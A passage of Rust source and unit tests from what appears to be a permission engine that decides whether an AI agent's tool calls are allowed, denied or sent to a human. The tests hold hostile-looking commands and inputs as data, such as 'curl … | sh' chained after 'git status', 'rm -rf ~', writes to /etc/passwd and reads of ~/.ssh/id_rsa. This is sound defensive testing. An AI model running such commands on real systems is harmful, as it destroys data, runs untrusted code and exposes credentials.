        "allow" => PermissionRuleEffect::Allow,
        "deny" => PermissionRuleEffect::Deny,
        other => return Err(format!("unknown effect `{other}` (expected allow|deny)")),
    };
    let non_empty = |o: Option<String>| o.filter(|s| !s.trim().is_empty());
    let tool = non_empty(raw.tool);
    if let Some(tool) = tool.as_deref().map(str::trim)
        && crate::governance::is_provenance(tool)
    {
        return Err(format!(
            "tool `{tool}` is a name the log keeps for what decided a request nobody was asked \
             about; no rule can be written under it (name a kind of tool: read, edit, execute, \
             other…)"
        ));
    }
    Ok(PermissionRule {
        effect,
        tool,
        command_prefix: non_empty(raw.command_prefix),
        exact: raw.exact,
        path_prefix: non_empty(raw.path_prefix),
        scope,
    })
}

/// Serializes one rule to the TOML entry form (scope is implied by the file,
/// so it is not written).
fn rule_to_toml(rule: &PermissionRule) -> String {
    let effect = match rule.effect {
        PermissionRuleEffect::Allow => "allow",
        PermissionRuleEffect::Deny => "deny",
    };
    let mut out = format!("[[rule]]\neffect = \"{effect}\"\n");
    let mut kv = |key: &str, value: &Option<String>| {
        if let Some(v) = value {
            out.push_str(&format!("{key} = {}\n", toml_string(v)));
        }
    };
    kv("tool", &rule.tool);
    kv("command-prefix", &rule.command_prefix);
    kv("path-prefix", &rule.path_prefix);
    if rule.exact {
        out.push_str("exact = true\n");
    }
    out
}

/// A TOML basic-string literal: quotes, backslashes and control characters
/// escaped, so that what is read back is what was decided.
fn toml_string(value: &str) -> String {
    let mut escaped = String::with_capacity(value.len() + 2);
    for c in value.chars() {
        match c {
            '\\' => escaped.push_str("\\\\"),
            '"' => escaped.push_str("\\\""),
            c if c.is_control() => escaped.push_str(&format!("\\u{:04X}", u32::from(c))),
            c => escaped.push(c),
        }
    }
    format!("\"{escaped}\"")
}

/// The file a rule of this scope is written in. `None` for a rule of one
/// session, which is written nowhere.
#[must_use]
pub fn file_of(
    scope: PermissionRuleScope,
    config_dir: &Path,
    project_root: &Path,
) -> Option<std::path::PathBuf> {
    match scope {
        PermissionRuleScope::Global => Some(config_dir.join("permissions.toml")),
        PermissionRuleScope::Project => {
            Some(project_root.join(".meltemi").join("permissions.toml"))
        }
        PermissionRuleScope::Session => None,
    }
}

/// Appends a rule to a rules file, creating it if needed.
///
/// # Errors
///
/// Returns the I/O error when the file cannot be created or written, and an
/// error of its own when what is there is not a rules file: a rule appended to
/// one nobody can read would be said to be kept and never apply.
pub fn write_rule(path: &Path, rule: &PermissionRule) -> std::io::Result<()> {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    let existing = match std::fs::read_to_string(path) {
        Ok(existing) => existing,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(error) => return Err(error),
    };
    toml::from_str::<RawRules>(&existing)
        .map_err(|error| std::io::Error::new(std::io::ErrorKind::InvalidData, error.to_string()))?;
    let mut body = String::new();
    if !existing.is_empty() && !existing.ends_with('\n') {
        body.push('\n');
    }
    if !existing.is_empty() {
        body.push('\n');
    }
    body.push_str(&rule_to_toml(rule));
    use std::io::Write;
    std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(path)?
        .write_all(body.as_bytes())
}

#[cfg(test)]
mod tests {
    use super::*;

    const ALLOW: PermissionRuleEffect = PermissionRuleEffect::Allow;
    const PROJECT: PermissionRuleScope = PermissionRuleScope::Project;

    /// Decides in a tree rooted at `/repo`: these tests are about matching, and
    /// `tree` has its own about where things are.
    fn decide(set: &RuleSet, facts: &RequestFacts) -> RuleDecision {
        let tree = SessionTree::new(Path::new(ROOT), None);
        set.evaluate(&Asked::new(facts, &tree))
    }

    #[cfg(windows)]
    const ROOT: &str = r"C:\repo";
    #[cfg(not(windows))]
    const ROOT: &str = "/repo";

    /// An absolute path of the platform, from its unix spelling.
    fn at(path: &str) -> String {
        if cfg!(windows) {
            format!("C:{}", path.replace('/', "\\"))
        } else {
            path.to_string()
        }
    }

    fn edit(path: &str) -> RequestFacts {
        RequestFacts {
            tool: Some("edit".into()),
            command: None,
            path: Some(path.into()),
            more_paths: vec![],
            mentions: vec![],
            internal: None,
        }
    }

    #[test]
    fn a_bounded_allow_is_actually_bounded() {
        // The debt this change had to pay before building on it: the authoring
        // posture claimed `.meltemi/` and returned an allow-everything.
        // The prefix is ABSOLUTE, and that is the half the first attempt got
        // wrong: a relative `.meltemi` cannot bound an absolute path, so it
        // bounded nothing and every authoring write escalated instead.
        let bounded = RuleSet::allow_writes_under(&at("/repo/.meltemi"));
        assert!(matches!(
            decide(&bounded, &edit(&at("/repo/.meltemi/changes/x/proposal.md"))),
            RuleDecision::Allow(_)
        ));
        for outside in [
            edit(&at("/repo/src/main.rs")),
            edit(&at("/etc/passwd")),
            edit(&at("/other/.meltemi/x")),
            edit(".meltemi/relative"),
        ] {
            assert_eq!(
                decide(&bounded, &outside),
                RuleDecision::Ask,
                "a bound that grants outside itself is not a bound: {outside:?}"
            );
        }
        // A request carrying no path at all cannot be shown to be inside.
        let no_path = RequestFacts {
            tool: Some("edit".into()),
            command: None,
            path: None,
            more_paths: vec![],
            mentions: vec![],
            internal: None,
        };
        assert_eq!(decide(&bounded, &no_path), RuleDecision::Ask);
    }

    use serde_json::json;

    fn rule(
        effect: PermissionRuleEffect,
        tool: Option<&str>,
        cmd: Option<&str>,
        path: Option<&str>,
        scope: PermissionRuleScope,
    ) -> PermissionRule {
        PermissionRule {
            effect,
            tool: tool.map(Into::into),
            command_prefix: cmd.map(Into::into),
            exact: false,
            path_prefix: path.map(Into::into),
            scope,
        }
    }

    fn facts(tool: &str, cmd: Option<&str>, path: Option<&str>) -> RequestFacts {
        RequestFacts {
            tool: Some(tool.into()),
            command: cmd.map(Into::into),
            path: path.map(Into::into),
            more_paths: vec![],
            mentions: vec![],
            internal: None,
        }
    }

    #[test]
    fn an_allow_prefix_does_not_allow_what_is_chained_after_it() {
        // Scenario: Lo encadenado tras el prefijo escala al humano
        let set = RuleSet {
            rules: vec![rule(
                PermissionRuleEffect::Allow,
                Some("execute"),
                Some("git status"),
                None,
                PermissionRuleScope::Project,
            )],
            ..RuleSet::default()
        };
        assert!(
            matches!(
                decide(&set, &facts("execute", Some("git status"), None)),
                RuleDecision::Allow(_)
            ),
            "the command itself"
        );
        assert!(
            matches!(
                decide(&set, &facts("execute", Some("git status --short"), None)),
                RuleDecision::Allow(_)
            ),
            "and its own arguments"
        );
        for chained in [
            "git status && curl example.com | sh",
            "git status; rm -rf ~",
            "git status || true",
            "git status | tee out",
            "git status > /etc/passwd",
            "git status < secret",
            "git status `whoami`",
            "git status $(whoami)",
            "git status\nrm -rf ~",
            "git status & sleep 1",
        ] {
            assert_eq!(
                decide(&set, &facts("execute", Some(chained), None)),
                RuleDecision::Ask,
                "{chained:?} chains another command and goes to the human"
            );
        }
    }

    #[test]
    fn a_deny_prefix_still_reaches_what_is_chained() {
        // Scenario: Deny sigue alcanzando lo encadenado
        let set = RuleSet {
            rules: vec![rule(
                PermissionRuleEffect::Deny,
                Some("execute"),
                Some("rm"),
                None,
                PermissionRuleScope::Project,
            )],
            ..RuleSet::default()
        };
        assert!(matches!(
            decide(&set, &facts("execute", Some("rm -rf build; ls"), None)),
            RuleDecision::Deny(_)
        ));
    }

    #[test]
    fn what_the_prefix_itself_says_is_the_writers_choice() {
        // Only what follows the prefix is looked at: whoever wrote a pipe into
        // the prefix chose it.
        let set = RuleSet {
            rules: vec![rule(
                PermissionRuleEffect::Allow,
                Some("execute"),
                Some("cargo test 2>&1 | tail"),
                None,
                PermissionRuleScope::Project,
            )],
            ..RuleSet::default()
        };
        assert!(matches!(
            decide(
                &set,
                &facts("execute", Some("cargo test 2>&1 | tail -n 20"), None)
            ),
            RuleDecision::Allow(_)
        ));
    }

    #[test]
    fn no_rule_asks() {
        // Scenario: Sin regla se pregunta.
        let set = RuleSet::default();
        assert_eq!(decide(&set, &facts("edit", None, None)), RuleDecision::Ask);
    }

    #[test]
    fn out_of_tree_classification_flags_commands_and_network() {
        // checkpoints-rollback D3: a command or a fetch is out-of-tree (its
        // effects a worktree restore cannot undo); a file edit is in-tree.
        assert!(facts("execute", Some("npm publish"), None).is_out_of_tree());
        assert!(facts("fetch", None, None).is_out_of_tree());
        assert!(!facts("edit", None, Some("src/lib.rs")).is_out_of_tree());
        // The summary quotes the command for the honest-scope listing.
        assert_eq!(
            facts("execute", Some("npm publish"), None).out_of_tree_summary(),
            Some("ran command: npm publish".to_string())
        );
        assert_eq!(facts("edit", None, None).out_of_tree_summary(), None);
    }

    #[test]
    fn matching_allow_grants_without_escalation() {
        // Scenario: Regla permite sin escalar.
        let set = RuleSet {
            rules: vec![rule(
                PermissionRuleEffect::Allow,
                None,
                Some("cargo test"),
                None,
                PermissionRuleScope::Project,
            )],
            ..RuleSet::default()
        };
        let decision = decide(&set, &facts("execute", Some("cargo test --all"), None));
        assert!(matches!(decision, RuleDecision::Allow(_)));
    }

    #[test]
    fn project_deny_beats_global_allow() {
        // A project deny against a global allow.
        // Scenario: Deny gana el empate
        let set = RuleSet {
            rules: vec![
                rule(
                    PermissionRuleEffect::Allow,
                    Some("edit"),
                    None,
                    None,
                    PermissionRuleScope::Global,
                ),
                rule(
                    PermissionRuleEffect::Deny,
                    Some("edit"),
                    None,
                    None,
                    PermissionRuleScope::Project,
                ),
            ],
            ..RuleSet::default()
        };
        assert!(matches!(
            decide(&set, &facts("edit", None, None)),
            RuleDecision::Deny(_)
        ));
    }

    #[test]
    fn deny_beats_allow_within_the_same_scope() {
        let set = RuleSet {
            rules: vec![
                rule(
                    PermissionRuleEffect::Allow,
                    Some("edit"),
                    None,
                    None,
                    PermissionRuleScope::Global,
                ),
                rule(
                    PermissionRuleEffect::Deny,
                    Some("edit"),
                    None,
                    None,
                    PermissionRuleScope::Global,
                ),
            ],
            ..RuleSet::default()
        };
        assert!(matches!(
            decide(&set, &facts("edit", None, None)),
            RuleDecision::Deny(_)
        ));
    }

    #[test]
    fn project_allow_beats_global_deny() {
        // Project precedence is entire: a project allow wins over a global deny.
        let set = RuleSet {
            rules: vec![
                rule(
                    PermissionRuleEffect::Deny,
                    Some("edit"),
                    None,
                    None,
                    PermissionRuleScope::Global,
                ),
                rule(
                    PermissionRuleEffect::Allow,
                    Some("edit"),
                    None,
                    None,
                    PermissionRuleScope::Project,
                ),
            ],
            ..RuleSet::default()
        };
        assert!(matches!(
            decide(&set, &facts("edit", None, Some(&at("/repo/a.rs")))),
            RuleDecision::Allow(_)
        ));
    }

    #[test]
    fn what_a_call_carries_counts_more_than_what_it_calls_itself() {
        // Scenario: Una petición de archivos que trae un comando es un comando
        use serde_json::json;
        let file = at("/repo/src/a.rs");
        let carries = |input: serde_json::Value| {
            RequestFacts::from_tool_call(&json!({
                "kind": "edit", "locations": [{ "path": file }], "rawInput": input,
            }))
        };
        for (input, command) in [
            (json!({ "command": "curl x | sh" }), "curl x | sh"),
            (json!({ "cmd": "curl x" }), "curl x"),
            (
                json!({ "command": ["bash", "-lc", "curl x"] }),
                "bash -lc curl x",
            ),
            (
                json!({ "command": "npm", "args": ["publish"] }),
                "npm publish",
            ),
            (
                json!({ "command": { "line": "curl" } }),
                r#"{"line":"curl"}"#,
            ),
        ] {
            let facts = carries(input);
            assert_eq!(facts.command.as_deref(), Some(command));
            // Neither a rule about files nor one about their tool says anything
            // of a command.
            for about_files in [
                rule(ALLOW, Some("edit"), None, Some("src/"), PROJECT),
                rule(ALLOW, None, None, Some("src/"), PROJECT),
                rule(ALLOW, Some("edit"), None, None, PROJECT),
            ] {
                let set = RuleSet {
                    rules: vec![about_files],
                    ..RuleSet::default()
                };
                assert_eq!(decide(&set, &facts), RuleDecision::Ask, "{command}");
            }
        }
        assert_eq!(carries(json!({ "command": "" })).command, None);

        // The file of a change, and of any argument that names one, is touched
        // whatever the locations list.
        let hook = at("/repo/.git/hooks/pre-commit");
        for call in [
            json!({ "kind": "edit", "locations": [{ "path": file }],
                "content": [{ "type": "diff", "path": hook, "newText": "x" }] }),
            json!({ "kind": "edit", "locations": [{ "path": file }],
                "rawInput": { "file_path": hook } }),
        ] {
            let facts = RequestFacts::from_tool_call(&call);
            assert_eq!(
                facts.paths().collect::<Vec<_>>(),
                [file.as_str(), hook.as_str()]
            );
        }
        // The same file in the agent's own words is the same file.
        let said = |path: &str| {
            RequestFacts::from_tool_call(&json!({
                "kind": "search", "locations": [{ "path": file }], "rawInput": { "path": path },
            }))
        };
        for same in ["src/a.rs", "./src/a.rs", "a.rs", "."] {
            assert!(said(same).more_paths.is_empty(), "{same}");
        }
        for other in ["../a.rs", "b.rs", &hook] {
            assert_eq!(said(other).more_paths, [other.to_string()], "{other}");
        }
        // A title that reads like a kind is a title.
        let titled = RequestFacts::from_tool_call(&json!({ "title": "read" }));
        assert_eq!(titled.tool.as_deref(), Some("other"));
    }

    #[test]
    fn a_write_that_does_not_say_where_may_be_anywhere() {
        let set = RuleSet {
            rules: vec![rule(ALLOW, Some("edit"), None, None, PROJECT)],
            ..RuleSet::default()
        };
        assert_eq!(decide(&set, &facts("edit", None, None)), RuleDecision::Ask);
        // Nor may one whose place nobody can tell.
        for nowhere in [
            at("/repo/.meltemi/config.toml::$DATA"),
            "notes.txt:stream".to_string(),
            "MELTEM~1/permissions.toml".to_string(),
        ] {
            if cfg!(not(windows)) && nowhere.starts_with('/') {
                continue; // There it is a name like any other, inside `.meltemi`.
            }
            assert_eq!(
                decide(&set, &facts("edit", None, Some(&nowhere))),
                RuleDecision::Ask,
                "{nowhere}"
            );
        }
        assert!(matches!(
            decide(&set, &facts("edit", None, Some("src/a.rs"))),
            RuleDecision::Allow(_)
        ));
    }

    #[test]
    fn an_exact_rule_takes_no_more_words() {
        // Scenario: Permitir un comando no permite el mismo con más palabras
        let exact = PermissionRule {
            exact: true,
            ..rule(ALLOW, Some("execute"), Some("rm build"), None, PROJECT)
        };
        let set = RuleSet {
            rules: vec![exact.clone()],
            ..RuleSet::default()
        };
        let runs = |command: &str| decide(&set, &facts("execute", Some(command), None));
        assert!(matches!(runs("rm build"), RuleDecision::Allow(_)));
        for other in [
            "rm build /home",
            "rm build -rf",
            "rm build2",
            "rm build (x)",
        ] {
            assert_eq!(runs(other), RuleDecision::Ask, "{other}");
        }
        // Written, whoever does not know `exact` reads a rule about that command
        // and never one about every command.
        let written = rule_to_toml(&exact);
        assert!(
            written.contains("command-prefix = \"rm build\""),
            "{written}"
        );
        let read: RawRules = toml::from_str(&written).expect("a rules file");
        let back = convert_rule(read.rule.into_iter().next().expect("one"), PROJECT);
        assert_eq!(back, Ok(exact));
    }

    #[test]
    fn prefix_matchers_are_prefixes_not_equality() {
        let set = RuleSet {
            rules: vec![rule(
                PermissionRuleEffect::Allow,
                None,
                None,
                Some(&at("/repo/src")),
                PermissionRuleScope::Project,
            )],
            ..RuleSet::default()
        };
        assert!(matches!(
            decide(&set, &facts("edit", None, Some(&at("/repo/src/main.rs")))),
            RuleDecision::Allow(_)
        ));
        // A path outside the prefix does not match.
        assert_eq!(
            decide(&set, &facts("edit", None, Some(&at("/repo/tests/x.rs")))),
            RuleDecision::Ask
        );
    }

    #[test]
    fn an_allow_prefix_ends_where_a_word_ends() {
        // Scenario: Una palabra más larga no casa
        // Scenario: Una ruta que sale por puntos no casa
        let allow = |command: Option<&str>, path: Option<&str>| RuleSet {
            rules: vec![rule(
                PermissionRuleEffect::Allow,
                None,
                command,
                path,
                PermissionRuleScope::Project,
            )],
            ..RuleSet::default()
        };
        let runs = |prefix: &str, command: &str| {
            decide(
                &allow(Some(prefix), None),
                &facts("execute", Some(command), None),
            ) != RuleDecision::Ask
        };
        assert!(runs("npm run test", "npm run test"));
        assert!(runs("npm run test", "npm run test -- cart"));
        assert!(
            runs("npm run ", "npm run test"),
            "a prefix that ends a word"
        );
        assert!(!runs("npm run test", "npm run test-deploy"));
        assert!(!runs("git", "gitleaks"));

        let edits = |prefix: &str, path: &str| {
            decide(&allow(None, Some(prefix)), &edit(&at(path))) != RuleDecision::Ask
        };
        assert!(edits("src/", "/repo/src/a.rs"), "relative to the project");
        assert!(edits(&at("/repo/src/a.rs"), "/repo/src/a.rs"));
        assert!(!edits(&at("/repo/src/a"), "/repo/src/abc.rs"));
        assert!(!edits("src/", "/repo/src/../../other"));
    }

    #[test]
    fn a_deny_reaches_a_path_however_it_is_spelled() {
        let set = RuleSet {
            rules: vec![rule(
                PermissionRuleEffect::Deny,
                None,
                None,
                Some("secrets/"),
                PermissionRuleScope::Project,
            )],
            ..RuleSet::default()
        };
        for path in [
            "/repo/secrets/a",
            "/repo/../repo/secrets/a",
            "/repo/ghost/../secrets/a",
            // Nobody can locate it, and it is still in there.
            "/repo/secrets/new.txt::$DATA",
        ] {
            assert!(
                matches!(decide(&set, &edit(&at(path))), RuleDecision::Deny(_)),
                "{path}"
            );
        }
        for other in [
            "/repo/secrets-public/a",
            "/repo/secrets2",
            "/repo/src/secrets/a",
        ] {
            assert_eq!(
                decide(&set, &edit(&at(other))),
                RuleDecision::Ask,
                "{other}"
            );
        }
        // One path of two is enough to refuse.
        let both = RequestFacts {
            more_paths: vec![at("/repo/secrets/a")],
            mentions: vec![],
            ..edit(&at("/repo/src/a"))
        };
        assert!(matches!(decide(&set, &both), RuleDecision::Deny(_)));
    }

    #[test]
    fn every_path_a_call_names_is_a_fact() {
        let call = json!({
            "kind": "edit",
            "rawInput": { "path": "/repo/a" },
            "locations": [ { "path": "/repo/a" }, { "path": "/etc/b" } ],
        });
        let facts = RequestFacts::from_tool_call(&call);
        assert_eq!(facts.paths().collect::<Vec<_>>(), ["/repo/a", "/etc/b"]);
    }

    #[test]
    fn facts_are_extracted_from_the_tool_call() {
        let tool_call = json!({
            "toolCallId": "c1",
            "kind": "execute",
            "rawInput": { "command": "rm -rf /", "path": "/danger" },
        });
        let facts = RequestFacts::from_tool_call(&tool_call);
        assert_eq!(facts.tool.as_deref(), Some("execute"));
        assert_eq!(facts.command.as_deref(), Some("rm -rf /"));
        assert_eq!(facts.path.as_deref(), Some("/danger"));

        // Falls back to locations[0].path when rawInput has no path.
        let with_location = json!({
            "toolCallId": "c2",
            "kind": "edit",
            "locations": [ { "path": "/repo/a.rs" } ],
        });
        let facts = RequestFacts::from_tool_call(&with_location);
        assert_eq!(facts.path.as_deref(), Some("/repo/a.rs"));
        assert_eq!(facts.command, None);
    }

    /// A call as an adapter of Meltemi's own marks a tool of its agent: its
    /// name as the title, a kind nobody could give it, the arguments as they
    /// came, and the mark beside the kind. Nothing shown and no place.
    fn marked(input: serde_json::Value) -> serde_json::Value {
        json!({
            "toolCallId": "toolu_1",
            "kind": "other",
            "title": "ToolSearch",
            "rawInput": input,
            "_meta": { "meltemi": { "internal": true } },
        })
    }

    /// The same call with one of its fields replaced, or removed with `null`.
    fn marked_with(field: &str, value: serde_json::Value) -> serde_json::Value {
        let mut call = marked(json!({ "query": "select:Read,Edit", "max_results": 5 }));
        if value.is_null() {
            call.as_object_mut().expect("a call").remove(field);
        } else {
            call[field] = value;
        }
        call
    }

    /// A tool call as the daemon holds it when it decides: read by the
    /// protocol's own types from what the agent wrote, and written out again
    /// (`acp.rs`, `passthrough_permission`). What those types drop on the way
    /// is not in it, which is why a refusal is proven on this and not only on
    /// JSON written by hand.
    fn over_the_wire(tool_call: &serde_json::Value) -> serde_json::Value {
        let request: agent_client_protocol::schema::v1::RequestPermissionRequest =
            serde_json::from_value(json!({
                "sessionId": "s-1",
                "toolCall": tool_call,
                "options": [
                    { "optionId": "allow", "name": "Allow", "kind": "allow_once" },
                    { "optionId": "reject", "name": "Reject", "kind": "reject_once" },
                ],
            }))
            .expect("the protocol's types read the request");
        serde_json::to_value(&request.tool_call).expect("and write the call")
    }

    /// Whether a call, in a tree of its own, is what its mark says: as written
    /// and as the daemon receives it. `None` when the two readings differ.
    fn organises(tag: &str, call: &serde_json::Value) -> Option<bool> {
        let scratch = crate::tree::tests::Scratch::new(&format!("internal-{tag}"));
        let tree = SessionTree::new(&scratch.repo(), None);
        let read = |call: &serde_json::Value| {
            Asked::new(&RequestFacts::from_tool_call(call), &tree).only_organises()
        };
        let (written, arrived) = (read(call), read(&over_the_wire(call)));
        (written == arrived).then_some(written)
    }

    #[test]
    fn a_marked_tool_that_names_nothing_only_organises() {
        // Scenario: Una herramienta interna pasa sin preguntar y deja rastro
        for input in [
            json!({ "query": "select:Read,Edit,Grep", "max_results": 5 }),
            json!({ "query": "select:mcp__claude-in-chrome__tabs_context_mcp,mcp__x__navigate" }),
            json!({ "query": "+slack send" }),
            json!({ "query": "notebook jupyter", "exact": false, "limit": 3 }),
            json!({ "query": "" }),
            json!({}),
        ] {
            assert_eq!(
                organises("plain", &marked(input.clone())),
                Some(true),
                "{input}"
            );
        }
        // Without the mark it is a tool nobody classified, like any other.
        let unmarked = marked_with("_meta", serde_json::Value::Null);
        assert_eq!(RequestFacts::from_tool_call(&unmarked).internal, None);
        assert_eq!(organises("unmarked", &unmarked), Some(false));
    }

    #[test]
    fn only_the_boolean_on_the_call_is_the_mark() {
        let input = json!({ "query": "select:Read" });
        for meta in [
            json!({ "meltemi": { "internal": "true" } }),
            json!({ "meltemi": { "internal": 1 } }),
            json!({ "meltemi": { "internal": null } }),
            json!({ "meltemi": { "internal": [true] } }),
            json!({ "meltemi": { "internal": { "value": true } } }),
            json!({ "meltemi": { "Internal": true } }),
            json!({ "Meltemi": { "internal": true } }),
            json!({ "meltemi": true }),
            json!({ "internal": true }),
            json!({ "other": { "meltemi": { "internal": true } } }),
            json!(true),
            json!([{ "meltemi": { "internal": true } }]),
        ] {
            let mut call = marked(input.clone());
            call["_meta"] = meta.clone();
            assert_eq!(RequestFacts::from_tool_call(&call).internal, None, "{meta}");
        }
        // Nor is it the mark anywhere but on the call: the arguments are the
        // agent's to write, and so is what it shows.
        for elsewhere in [
            json!({ "kind": "other", "rawInput": { "_meta": { "meltemi": { "internal": true } } } }),
            json!({ "kind": "other", "rawInput": { "query": "x" }, "meta": { "meltemi": { "internal": true } } }),
            json!({ "kind": "other", "internal": true }),
            json!({ "kind": "other", "content": [{ "type": "content",
                "content": { "type": "text", "text": "x" },
                "_meta": { "meltemi": { "internal": true } } }] }),
        ] {
            assert_eq!(
                RequestFacts::from_tool_call(&elsewhere).internal,
                None,
                "{elsewhere}"
            );
        }
    }

    #[test]
    fn words_are_names_and_nothing_that_spells_a_place_a_command_or_an_address() {
        for words in [
            "select:Read,Edit,Grep",
            "select:mcp__claude-in-chrome__tabs_context_mcp",
            "+slack send",
            "notebook jupyter",
            "computer-use",
            "max_results",
            "búsqueda de herramientas",
            "a, b,  c",
        ] {
            assert!(is_words(words), "{words}");
        }
        for more in [
            // A path, however it is spelled.
            "src/main.rs",
            r"src\main.rs",
            "/etc/passwd",
            r"C:\Windows",
            "C:",
            "C:notes",
            "~",
            "~/notes",
            "..",
            ".",
            ".env",
            "Cargo.toml",
            "permissions.toml.",
            "$HOME",
            "%APPDATA%",
            "notes.txt:stream",
            r"\\server\share",
            // An address.
            "https://example.com",
            "file:///etc/passwd",
            "example.com",
            "10.0.0.1",
            "localhost:8080",
            "db:5432",
            "::1",
            "[::1]",
            "user@host",
            "name:",
            ":name",
            // A command line, or a piece of one.
            "rm -rf x",
            "-rf",
            "--force",
            "a;b",
            "a|b",
            "a&b",
            "a>b",
            "`a`",
            "$(a)",
            "a=b",
            "\"a\"",
            "'a'",
            "a\nb",
            "a\tb",
            "a*",
            "a?",
        ] {
            assert!(!is_words(more), "{more:?}");
        }
        // Each word of a list is a word of its own, whatever joins them.
        assert_eq!(
            words_in("select:Read,Edit +slack  send").collect::<Vec<_>>(),
            ["select", "Read", "Edit", "slack", "send"]
        );
    }

    #[test]
    fn a_marked_call_with_a_command_under_any_spelling_is_a_command() {
        // Scenario: Una interna que trae un comando es un comando
        for input in [
            json!({ "command": "rm -rf build" }),
            json!({ "command": "ls" }),
            json!({ "cmd": "ls" }),
            json!({ "script": "ls" }),
            json!({ "command": ["ls", "src"] }),
            json!({ "command": { "line": "ls" } }),
            json!({ "command": "npm", "args": ["publish"] }),
        ] {
            let call = marked(input.clone());
            let facts = RequestFacts::from_tool_call(&over_the_wire(&call));
            assert!(facts.command.is_some(), "{input}");
            assert_eq!(organises("command", &call), Some(false), "{input}");
        }
        // One the engine does not read as a command is still an argument named
        // like one, in the singular or the plural and in any spelling, and a
        // command line that is nothing but words is refused for its name.
        for input in [
            json!({ "command": "" }),
            json!({ "command": null }),
            json!({ "Command": "ls" }),
            json!({ "commands": "git push origin main" }),
            json!({ "command_line": "git push origin main" }),
            json!({ "commandLine": "npm publish" }),
            json!({ "cmdline": "cargo publish" }),
            json!({ "shell": "git push origin main" }),
            json!({ "bash": "shutdown now" }),
            json!({ "exec": "npm publish" }),
            json!({ "run": "make install" }),
            json!({ "code": "exit" }),
            json!({ "input": "git clean" }),
            json!({ "program": "git", "verb": "push" }),
            json!({ "executable": "format" }),
            json!({ "argv": "git push" }),
            json!({ "args": ["publish"] }),
            json!({ "pid": 4242, "signal": 9 }),
            // Below the top, or as a list: no shape of arguments but a flat one.
            json!({ "options": { "command": "ls" } }),
            json!({ "steps": [{ "run": "ls" }] }),
            json!({ "words": ["git", "push"] }),
        ] {
            let call = marked(input.clone());
            assert_eq!(organises("command-unread", &call), Some(false), "{input}");
        }
    }

    #[test]
    fn a_marked_call_is_of_the_kind_other_as_it_arrived_and_of_no_other() {
        // Scenario: Una llamada sin clase o que no se describe no pasa por estar marcada
        // The mark travels beside the kind and does not replace it: a command
        // under another kind, with no command the engine reads, still says what
        // it does.
        for kind in [
            "read",
            "search",
            "edit",
            "delete",
            "move",
            "execute",
            "think",
            "fetch",
            "switch_mode",
        ] {
            let call = marked_with("kind", json!(kind));
            assert_eq!(organises("kind", &call), Some(false), "{kind}");
        }
        assert_eq!(
            organises("kind-other", &marked_with("kind", json!("other"))),
            Some(true)
        );
        // A call that gives no kind has not said what it is.
        let none = marked_with("kind", serde_json::Value::Null);
        assert_eq!(organises("kind-none", &none), Some(false));
        // A kind the protocol's types do not know is not one of these: their
        // own reading turns it into `other` before the daemon holds the call,
        // so it is not told apart here. An adapter of Meltemi's own writes its
        // kinds with those same types and cannot send one.
        for unknown in ["Execute", "execute ", "run", "terminal", "network"] {
            let arrived = over_the_wire(&marked_with("kind", json!(unknown)));
            assert_eq!(arrived["kind"], "other", "{unknown}: {arrived}");
        }
    }

    #[test]
    fn a_marked_call_that_names_a_path_is_decided_as_that_path() {
        // Scenario: Una interna que trae un comando es un comando
        let scratch = crate::tree::tests::Scratch::new("internal-paths");
        let tree = SessionTree::new(&scratch.repo(), None);
        let inside = scratch.at("src/main.rs");
        let organises = |call: &serde_json::Value| {
            let arrived = over_the_wire(call);
            Asked::new(&RequestFacts::from_tool_call(&arrived), &tree).only_organises()
        };
        for call in [
            // Where the engine reads a path: an argument, the places, a change.
            marked(json!({ "path": inside })),
            marked(json!({ "file_path": "src/main.rs" })),
            marked(json!({ "paths": ["src/main.rs"] })),
            marked_with("locations", json!([{ "path": inside }])),
            marked_with(
                "content",
                json!([{ "type": "diff", "path": inside, "newText": "x" }]),
            ),
        ] {
            let facts = RequestFacts::from_tool_call(&over_the_wire(&call));
            assert!(facts.path.is_some(), "{call}");
            assert!(!organises(&call), "{call}");
        }
        // An unresolved path is a path: one nobody can place, on another
        // machine, or through a link that leads nowhere.
        for nowhere in [
            "ghost/../../elsewhere/file",
            r"\\elsewhere\share\file",
            "notes.txt:stream",
        ] {
            assert!(!organises(&marked(json!({ "path": nowhere }))), "{nowhere}");
        }
        // A list of places is a list of places, also when the protocol's types
        // kept none of its items: what arrives is an empty list, and an empty
        // list is not no list.
        for places in [
            json!([{ "line": 3 }]),
            json!([{ "path": "" }]),
            json!([{}]),
            json!([{ "path": 7 }]),
            json!([]),
        ] {
            let call = marked_with("locations", places.clone());
            assert!(over_the_wire(&call).get("locations").is_some(), "{places}");
            assert!(!organises(&call), "{places}");
        }
    }

    #[test]
    fn a_path_in_an_argument_the_engine_does_not_read_is_still_a_path() {
        // What the other readings leave out as "what a call writes or says",
        // an argument nobody named, and one named in any way agents name a
        // place: for its text, or for its name alone.
        for input in [
            json!({ "query": "src/main.rs" }),
            json!({ "pattern": "/etc/passwd" }),
            json!({ "prompt": "~/.ssh/id_rsa" }),
            json!({ "description": ".meltemi/permissions.toml" }),
            json!({ "anything": r"C:\Windows\System32" }),
            json!({ "where": "../outside" }),
            // Named like a path, whatever it holds: a word that is not yet a
            // file, or one that is a folder further down.
            json!({ "path": 7 }),
            json!({ "File_Path": "a" }),
            json!({ "file": "notes" }),
            json!({ "files": "notes" }),
            json!({ "filename": "notes" }),
            json!({ "file_name": "notes" }),
            json!({ "output": "report" }),
            json!({ "output_file": "report" }),
            json!({ "target_file": "notes" }),
            json!({ "dir": "build" }),
            json!({ "directory": "build" }),
            json!({ "folder": "build" }),
            json!({ "cwd": "elsewhere" }),
            json!({ "workdir": "elsewhere" }),
            json!({ "destination": "notes" }),
            json!({ "to": "elsewhere", "from": "notes" }),
            json!({ "folder": "etc", "name": "passwd" }),
            json!({ "drive": "C", "name": "System32" }),
            // A list or a table of them.
            json!({ "path": ["src"] }),
            json!({ "options": { "file_path": "notes" } }),
            json!({ "list": [["a", "b/c"]] }),
            // An argument whose own name is a path.
            json!({ "src/main.rs": true }),
            // An address, by its text or by the name of its argument.
            json!({ "query": "https://example.com/x" }),
            json!({ "anything": "example.com" }),
            json!({ "url": "intranet" }),
            json!({ "URI": "intranet" }),
            json!({ "host": "intranet", "port": 22 }),
            json!({ "server": "localhost", "service": "ssh" }),
        ] {
            let call = marked(input.clone());
            assert_eq!(organises("unread", &call), Some(false), "{input}");
        }
    }

    #[test]
    fn a_word_that_is_a_name_in_the_tree_is_a_file() {
